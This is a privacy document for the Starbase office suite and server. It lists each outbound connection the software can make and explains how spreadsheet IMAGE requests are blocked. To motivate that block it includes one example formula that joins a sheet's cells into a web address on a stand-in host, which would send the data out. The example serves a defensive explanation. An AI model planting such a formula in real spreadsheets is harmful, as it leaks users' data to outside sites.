# Privacy: what Starbase connects to

**By default, Starbase makes no connection to anyone.** No telemetry, no crash reports, no
usage statistics, no update check, no fonts or scripts fetched from other sites. Everything
below happens only when you (or whoever runs your Starbase server) set it up or ask for it.

## Every outbound connection Starbase can make

| What | Which program | When | Goes to | What it sends |
|---|---|---|---|---|
| Connect to a server | Desktop: Docs, Sheets, Drive | Only after you choose **Connect to a server…** and type an address | The Starbase server you typed in | Your device sign-in token and the files you open or save there |
| Signing in with your own login service (OIDC) | Server | Only when its operator sets `STARBASE_OIDC_*` (see the [Docker guide](install/docker.md)) | The login service the operator named | The standard sign-in requests: discovery, token exchange, key fetch |
| Update check of the desktop programs | Desktop: Docs, Sheets, Drive | Only when you turn it on (Docs: **Help › Check for updates**; Sheets and Drive: **File › Settings › Check for updates when Starbase starts**), or each time you click **Check for updates now** | GitHub's API: `api.github.com/repos/DomeShifter/Starbase/releases` (Starbase's own releases, never WordCraft's or GridCraft's) | An ordinary web request: no files and no personal data, only what any web request carries, such as your IP address. [GitHub's privacy statement](https://docs.github.com/site-policy/privacy-policies/github-general-privacy-statement) |
| Whether a new Starbase is out, for the server's owner | Server | Only when the owner says yes to being told about new versions (**Settings › Appearance › Tell me about new versions**, off until then): at once, and then once a day. And each time the owner presses **Look now**, also while it is off: that press is a yes to one request, at most one a minute. Never on a server without accounts (`STARBASE_AUTH=off`). HTTPS only, redirects are not followed | GitHub's API: `api.github.com/repos/DomeShifter/Starbase/releases/latest` | A plain request with the name `Starbase` and nothing else: not which version you have, and nothing about your files or the people on the server. GitHub sees your server's internet address. [GitHub's privacy statement](https://docs.github.com/site-policy/privacy-policies/github-general-privacy-statement) |
| Pictures from web addresses (`=IMAGE("https://…")`) | Web: Sheets | When a spreadsheet with an IMAGE formula is open: at once in your own spreadsheets; in any other spreadsheet only after you press **Allow** (see [External content](#external-content-in-spreadsheets)) | The address in the formula | A normal browser request for that address, including anything the formula put in it |
| Link page preview | Server (web: Sheets) | Only if the owner turned on **People › Link previews** (off by default), and only when someone rests the pointer on a web link in a sheet | That one web page (and its small picture). Addresses on your own network are never fetched; 5 seconds, 256 KB of page, at most 3 redirects | A plain request from the server, never from the browser: no files and no personal data |
| Face models | Server (Photos) | Only when the owner presses **Download face models** in Photos › People (face grouping is off by default). HTTPS only | `github.com` and its download hosts (`media.githubusercontent.com`) for the face finder, and `huggingface.co` for the face recogniser | An ordinary download request, one per model file. No pictures, names or faces are sent. GitHub and Hugging Face see your server's internet address, and `Starbase/` with its version number as the name of the program that asks |
| AI tag models and word list | Server (Photos) | Only when the owner presses the download for AI tags (Photos settings), and, once tags are on, to fetch the tag word list if it isn't on the server yet. HTTPS only | `github.com` and its download hosts: this project's own release (`DomeShifter/Starbase`, the `models-…` files) | An ordinary download request. No pictures or tags are sent. GitHub sees your server's internet address, and `Starbase/` with its version number as the name of the program that asks. The operator can instead point `STARBASE_TAGS_WORDS` at a file or an `https://` address of their own |
| Larger maps (Photos › Places) | Server (Photos) | Only when the owner presses **Download**, **Continue** or **Update** under **Map detail** (Settings › Photos, or the button on the map in Places). Nothing looks for newer maps: the server knows only those its own version lists. HTTPS only | `github.com` and its download hosts: this project's own release (`DomeShifter/Starbase`, the `map-…` files) | Ordinary download requests, one for every 16 MB of the file. No pictures, places or names are sent. GitHub sees your server's internet address, and `Starbase/` with its version number as the name of the program that asks |
| Map tiles (Photos › Places) | Server (Photos) | Only when whoever runs the server sets `STARBASE_MAP_TILES`; the map Starbase comes with is drawn by your own server from a file in the image and never connects (which pieces somebody looks at is not logged). Fetched by the server, never by your browser | The tile host the operator named | The tile numbers (which part of the world is on screen) and the server's address. No picture, place name or file |
| Grammar and spelling check (LanguageTool) | Server (web: Docs) | Only when whoever runs the server sets `STARBASE_LANGUAGETOOL_URL` (the Docker guide's optional `languagetool` service) | The grammar service the operator named. In the supplied compose file it is a container on a private network with no way out to the internet | **The text of the document being checked**, paragraph by paragraph. Nothing is stored by the supplied service. If you point it at someone else's LanguageTool, they receive your text |

The update check of the desktop programs is **off** on a new install. Turning it on in one Starbase desktop program
turns it on for all of them on that computer (the setting is kept in `updates.json` in
Starbase's settings folder: `~/.config/starbase`, or `%APPDATA%\starbase` on Windows). When it
finds a newer release it tells you and offers the download; nothing is installed without your
say-so.

The server's own check is a separate setting, and it is **off** too. From the answer the server
uses only the number of the latest version. It downloads and installs nothing.

In `.starsheets/updates.json` in the storage folder it keeps that number, the owner's answer, when it
last asked GitHub and how that went, when it asks again, and a version the owner put away. It also
keeps when it first noticed an account, so that it doesn't ask the owner about this on the first
day. That is there before the owner has answered too.

## What never connects out

- **The web apps** (Sheets, Docs and Drive in a browser) talk only to the Starbase server that
  served them, apart from IMAGE pictures (above). They never check for updates themselves: only the server does, and only if its
  owner wants that (above). The server, and its Docker image, are updated by the person who runs it.
- **The server** stores your files on the machine it runs on. It contacts other systems only
  when its operator sets that up or the owner asks for it: a login service, whether a new version is out, link previews,
  model downloads, larger maps, map tiles and the grammar service, all in the table above (backups go to a
  folder the operator chooses).
- **Spelling and language data:** the English spelling dictionaries (British and American) are
  downloaded from the Starbase server you are using, on first use, and kept by your browser; they
  never come from another site. The other language data is built into the programs. (The
  language-pack downloader in the WordCraft engine is not switched on in Starbase.)

## External content in spreadsheets

A formula can build a web address out of a sheet's data, for example
`=IMAGE("https://example.com/?"&TEXTJOIN(",",1,A1:Z99))`. Loading that picture would send the
data to that site. So StarSheets blocks such requests in any
spreadsheet that isn't yours until you agree:

- **Your own spreadsheets** (ones you made in Starbase, in your own folder, last changed by you)
  load web pictures as before.
- **Any other spreadsheet** (shared with you by someone else, uploaded or opened from a file, or
  a copy of one of those) loads nothing from the web. Each IMAGE cell shows a grey "blocked"
  picture, and a slim bar under the toolbar says **External content is blocked · Allow**.
- **Allow** loads the pictures and is remembered for you and that file on the server (in your
  personal settings, next to your starred files). A file not yet saved to the server is allowed
  for that tab only; the choice moves with it when it is saved.
- Only IMAGE reaches the web today. IMPORTRANGE works, but only between files on the same
  Starbase server (it reads the other file with the rights of the person it runs for, and never
  touches the web). IMPORTDATA, IMPORTHTML, IMPORTXML, IMPORTFEED and WEBSERVICE aren't built
  yet; when they are, they go through the same guard.
- The desktop app doesn't load web pictures at all yet.

## Connections that stay on your own computer

These never leave the machine, and happen only when you use the feature:

- **Read aloud** (Docs, desktop) talks to the computer's own speech service.
- **Citations from Zotero** (Docs, desktop) talk to the Zotero app running on the same
  computer (its local port), if you have it.
- **Links** in a document or sheet open in your browser only when you click them (Sheets asks
  first, unless its link card already shows the whole address). Sheets' link card, which shows
  when you rest the pointer on a link, makes no request at all: it shows only the address
  already in the cell, with a plain globe instead of the site's own icon, and no page preview.

## What other people on the same server see

Everybody who has a spreadsheet, document or presentation open sees who else has it open: their name, picture
and whether they can edit it, and their username when two of them have the same name. That goes for people who
may only view it too.

- In a spreadsheet they also see which cells you have selected, with your name.
- In a document or presentation they also see that you are editing it, while you have changes that are not saved
  yet and for up to a minute after. They don't see where you are in it or what you type before it is saved.

Somebody who opens a file through a public link, without signing in, isn't shown to others and isn't shown who
is there. On a server without sign-in, people are called "Guest 1", "Guest 2" and so on. Nothing of this is kept:
it is gone when you close the file.

## Checking it yourself

The update checks live in `stardocs/app/src/updates.rs`, `starsheets/app/src/updates.rs` and
`starsheets/crates/connect` (`update_check_on`). Each program has a test that launching it
starts no update check (`no_update_check_starts_at_launch`). The server's check is
`starsheets/crates/server/src/updatecheck.rs`; its tests (`updatecheck_tests.rs`) count the
requests: none before the owner says yes, and none while it is off unless **Look now** is pressed.

If you find Starbase connecting anywhere this page doesn't list, please
[open an issue](https://github.com/DomeShifter/Starbase/issues): it is a bug.
